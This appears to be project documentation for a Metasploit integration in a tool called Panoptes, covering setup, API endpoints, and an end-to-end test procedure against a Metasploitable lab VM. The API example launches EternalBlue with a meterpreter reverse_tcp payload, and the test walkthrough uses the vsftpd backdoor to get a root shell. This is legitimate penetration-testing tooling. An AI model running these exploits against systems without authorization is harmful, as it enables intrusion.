# Metasploit Framework Integration

This document covers the setup, usage, and end-to-end testing of the Metasploit Framework integration in Panoptes.

## Overview

The Metasploit integration enables users to:
- Browse and search available Metasploit exploits
- Execute exploits against target systems
- Manage and interact with active Metasploit sessions
- Stream session output in real-time via WebSocket

## Prerequisites

### Required Software

1. **Metasploit Framework** - Install from [https://metasploit.com](https://metasploit.com)
2. **PostgreSQL** - Required by Metasploit for database operations
3. **Ruby** - Runtime for Metasploit Framework

### Installation (Ubuntu/Debian)

```bash
# Install PostgreSQL
sudo apt-get update
sudo apt-get install postgresql postgresql-contrib

# Install Metasploit Framework
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
chmod 755 msfinstall
./msfinstall
```

### Installation (macOS)

```bash
# Install PostgreSQL
brew install postgresql
brew services start postgresql

# Install Metasploit Framework
brew install metasploit
```

## Configuration

### Environment Variables

Set the following environment variables before starting the supervisor:

```bash
# Required
export MSF_RPC_PASSWORD="your_secure_password_here"

# Optional (defaults shown)
export MSF_RPC_HOST="127.0.0.1"
export MSF_RPC_PORT="55553"
export MSF_RPC_USERNAME="msf"
export MSF_RPC_SSL="true"
```

**Security Note**: Never commit `MSF_RPC_PASSWORD` to version control. Use a `.env` file or secure secret management.

### Starting msfrpcd

Start the Metasploit RPC daemon:

```bash
# Start msfrpcd in foreground with custom token timeout
msfrpcd -U msf -P your_secure_password_here -p 55553 -a 127.0.0.1 -t 600 -f

# Options:
#   -U: Username (default: msf)
#   -P: Password (required - must match MSF_RPC_PASSWORD)
#   -p: Port (default: 55553)
#   -a: Bind address (use 127.0.0.1 for localhost only - SECURITY CRITICAL)
#   -t: Token timeout in seconds (default: 300, recommended: 600+)
#   -f: Run in foreground (for testing - omit for background mode)
```

**Security Critical**: Always bind msfrpcd to `127.0.0.1` (localhost only). Never expose it to external networks.

## Usage

### Web UI

1. **Navigate to Metasploit Panel**
   - Open the dashboard at `http://localhost:3000`
   - Click on the Metasploit tab in the navigation

2. **Browse Exploits**
   - Click the "Exploits" tab
   - Use the search box to filter by name or description
   - Filter by rank using the dropdown
   - Navigate pages using Previous/Next buttons

3. **Execute an Exploit**
   - Click the "Run" button on an exploit
   - Fill in required options (RHOST, LHOST, etc.)
   - Optional: Add payload selection
   - Click "Execute"
   - View execution result (session ID or error message)

4. **Manage Sessions**
   - Click the "Sessions" tab
   - View list of active sessions with target info
   - Click a session to select it
   - Enter commands in the shell input
   - Click "Send" to execute
   - View command output in real-time

### API Endpoints

#### Check Status

```bash
curl -X GET http://localhost:8000/api/metasploit/status \
  -H "Authorization: Bearer YOUR_TOKEN"
```

#### List Exploits

```bash
curl -X GET "http://localhost:8000/api/metasploit/exploits?page=1&limit=50&search=windows" \
  -H "Authorization: Bearer YOUR_TOKEN"
```

#### Execute Exploit

```bash
curl -X POST http://localhost:8000/api/metasploit/exploits/exploit%2Fwindows%2Fsmb%2Fms17_010_eternalblue/execute \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "options": {
      "RHOST": "192.168.1.100",
      "LHOST": "192.168.1.50"
    },
    "payload": "windows/x64/meterpreter/reverse_tcp"
  }'
```

#### List Sessions

```bash
curl -X GET http://localhost:8000/api/metasploit/sessions \
  -H "Authorization: Bearer YOUR_TOKEN"
```

#### Execute Session Command

```bash
curl -X POST http://localhost:8000/api/metasploit/sessions/1/execute \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "command": "sysinfo"
  }'
```

## End-to-End Testing

### Test Environment Setup

For safe E2E testing without real targets, use Metasploitable (a deliberately vulnerable VM):

1. Download Metasploitable 2 or 3 from [https://sourceforge.net/projects/metasploitable/](https://sourceforge.net/projects/metasploitable/)
2. Import into VirtualBox or VMware
3. Start the VM and note its IP address
4. Configure network to host-only or isolated network

### E2E Test Procedure

#### Step 1: Start Services

```bash
# Terminal 1: Start PostgreSQL (if not running)
sudo systemctl start postgresql
# or on macOS: brew services start postgresql

# Terminal 2: Start msfrpcd
msfrpcd -U msf -P testpassword123 -p 55553 -a 127.0.0.1 -t 600 -f

# Terminal 3: Set environment and start supervisor API
export MSF_RPC_PASSWORD="testpassword123"
uvicorn supervisor.api.main:app --reload --host 0.0.0.0 --port 8000

# Terminal 4: Start dashboard
cd dashboard && npm run dev
```

#### Step 2: Verify Service Health

```bash
# Check msfrpcd connectivity
curl -X GET http://localhost:8000/api/metasploit/status

# Expected response:
# {
#   "status": "ok",
#   "service": "metasploit",
#   "available": true
# }
```

#### Step 3: Browse Exploits

1. Open browser to `http://localhost:3000`
2. Navigate to Metasploit tab
3. Click "Exploits" tab
4. Search for "vsftpd" (common vulnerable service in Metasploitable)
5. Verify exploit list displays results
6. Verify pagination works

**Expected**: Exploits tab shows searchable, paginated list with rank indicators.

#### Step 4: Execute Test Exploit

For safe testing with Metasploitable:

1. Select exploit: `exploit/unix/ftp/vsftpd_234_backdoor`
2. Click "Run" button
3. Fill in options:
   - RHOST: `<Metasploitable IP>` (e.g., 192.168.56.101)
   - Leave other options as default
4. Click "Execute"
5. Observe execution result

**Expected**: Success message with session ID (if Metasploitable is running and vulnerable), or error message with details.

#### Step 5: Verify Session Appears

1. Click "Sessions" tab
2. Verify new session appears in list (if exploit succeeded)
3. Check session details:
   - Session ID
   - Target IP
   - Session type
   - Status indicator (green = active)

**Expected**: Sessions tab shows active session with correct metadata.

#### Step 6: Send Command to Session

1. Click on the session to select it
2. In the shell input, type: `whoami`
3. Click "Send"
4. Observe command output in the terminal

**Expected**: Command appears in green, output appears in white, showing the username (e.g., "root" for vsftpd backdoor).

#### Step 7: Test Real-Time Streaming

1. With session still selected, type: `ls -la`
2. Click "Send"
3. Verify output streams in real-time

**Expected**: Directory listing appears immediately in the session output.

#### Step 8: Test Error Handling

1. Try executing an invalid command: `invalidcommand123`
2. Verify error is displayed in red
3. Try selecting a non-existent session ID via API:
   ```bash
   curl -X POST http://localhost:8000/api/metasploit/sessions/999/execute \
     -H "Authorization: Bearer YOUR_TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"command": "pwd"}'
   ```
4. Verify 404 response

**Expected**: Errors are clearly displayed and handled gracefully.

### Automated E2E Test Script

A helper script for automated E2E verification:

```bash
#!/bin/bash
# scripts/test_metasploit_e2e.sh

set -e

echo "=== Metasploit E2E Test ==="

# Check prerequisites
if ! command -v msfrpcd &> /dev/null; then
    echo "ERROR: msfrpcd not found. Install Metasploit Framework first."
    exit 1
fi

if [ -z "$MSF_RPC_PASSWORD" ]; then
    echo "ERROR: MSF_RPC_PASSWORD not set"
    exit 1
fi

# Test 1: Status check
echo "Test 1: Checking Metasploit service status..."
STATUS=$(curl -s http://localhost:8000/api/metasploit/status)
if echo "$STATUS" | grep -q '"available":true'; then
    echo "✓ Status check passed"
else
    echo "✗ Status check failed: $STATUS"
    exit 1
fi

# Test 2: List exploits
echo "Test 2: Listing exploits..."
EXPLOITS=$(curl -s "http://localhost:8000/api/metasploit/exploits?limit=10")
if echo "$EXPLOITS" | grep -q '"exploits":\['; then
    echo "✓ Exploit listing passed"
else
    echo "✗ Exploit listing failed: $EXPLOITS"
    exit 1
fi

# Test 3: Search functionality
echo "Test 3: Testing search..."
SEARCH_RESULTS=$(curl -s "http://localhost:8000/api/metasploit/exploits?search=vsftpd")
if echo "$SEARCH_RESULTS" | grep -q 'vsftpd'; then
    echo "✓ Search passed"
else
    echo "✗ Search failed: $SEARCH_RESULTS"
    exit 1
fi

# Test 4: List sessions
echo "Test 4: Listing sessions..."
SESSIONS=$(curl -s http://localhost:8000/api/metasploit/sessions)
if echo "$SESSIONS" | grep -q '"sessions":\['; then
    echo "✓ Session listing passed"
else
    echo "✗ Session listing failed: $SESSIONS"
    exit 1
fi

echo ""
echo "=== E2E Tests Passed ==="
echo ""
echo "Manual tests remaining:"
echo "  1. Execute exploit via Web UI"
echo "  2. Verify session appears in Sessions tab"
echo "  3. Send command to session and verify output"
```

Save as `scripts/test_metasploit_e2e.sh` and run:

```bash
chmod +x scripts/test_metasploit_e2e.sh
export MSF_RPC_PASSWORD="testpassword123"
./scripts/test_metasploit_e2e.sh
```

## Security Considerations

### Authentication

All Metasploit endpoints require authentication via Bearer token. Unauthorized requests receive a 401 response.

### Rate Limiting

Exploit execution is rate-limited to 10 requests per minute per user to prevent abuse.

### Input Validation

All exploit options and session commands are validated to prevent:
- Command injection
- Path traversal attacks
- Null byte injection
- Control character injection

### Output Sanitization

Session output is sanitized before display to prevent XSS attacks in the Web UI.

### Network Security

**CRITICAL**: msfrpcd MUST be bound to 127.0.0.1 (localhost) only. Never expose it to external networks.

### Audit Logging

All Metasploit operations are logged with:
- Timestamp
- User/token
- Action performed
- Target information
- Result

## Troubleshooting

### msfrpcd Connection Failed

**Symptom**: `/api/metasploit/status` returns `available: false`

**Solutions**:
1. Verify msfrpcd is running: `ps aux | grep msfrpcd`
2. Check password matches: `echo $MSF_RPC_PASSWORD`
3. Verify port is correct: `netstat -an | grep 55553`
4. Check logs: `tail -f logs/supervisor.log`

### Exploit Execution Timeout

**Symptom**: Exploit hangs or returns timeout error

**Solutions**:
1. Increase token timeout: `msfrpcd -t 1200`
2. Check target is reachable: `ping <RHOST>`
3. Verify firewall rules allow outbound connections
4. Check exploit requirements in Metasploit documentation

### Session Command No Output

**Symptom**: Commands sent but no output appears

**Solutions**:
1. Verify session is still active: Check Sessions tab
2. Session may require interactive shell: Try `shell` command first
3. Check command syntax is correct for target OS
4. View API logs for errors

### Rate Limit Exceeded

**Symptom**: 429 Too Many Requests error

**Solutions**:
1. Wait 60 seconds for rate limit window to reset
2. Check `Retry-After` header for exact wait time
3. Reduce exploit execution frequency

## Testing

### Unit Tests

```bash
# Run Metasploit module tests
pytest tests/test_metasploit.py -v --cov=supervisor/metasploit

# Expected: >80% coverage, all tests pass
```

### Integration Tests

```bash
# Run API endpoint tests
pytest tests/api/test_metasploit.py -v

# Expected: All endpoints tested, auth enforced
```

### Security Tests

```bash
# Check for secrets in code
python auto-claude/scan_secrets.py --all-files

# SAST scan
bandit -r supervisor/metasploit.py

# Expected: No high severity issues, no secrets
```

## References

- [Metasploit Framework Documentation](https://docs.metasploit.com/)
- [pymetasploit3 Library](https://github.com/DanMcInerney/pymetasploit3)
- [Metasploitable VMs](https://sourceforge.net/projects/metasploitable/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
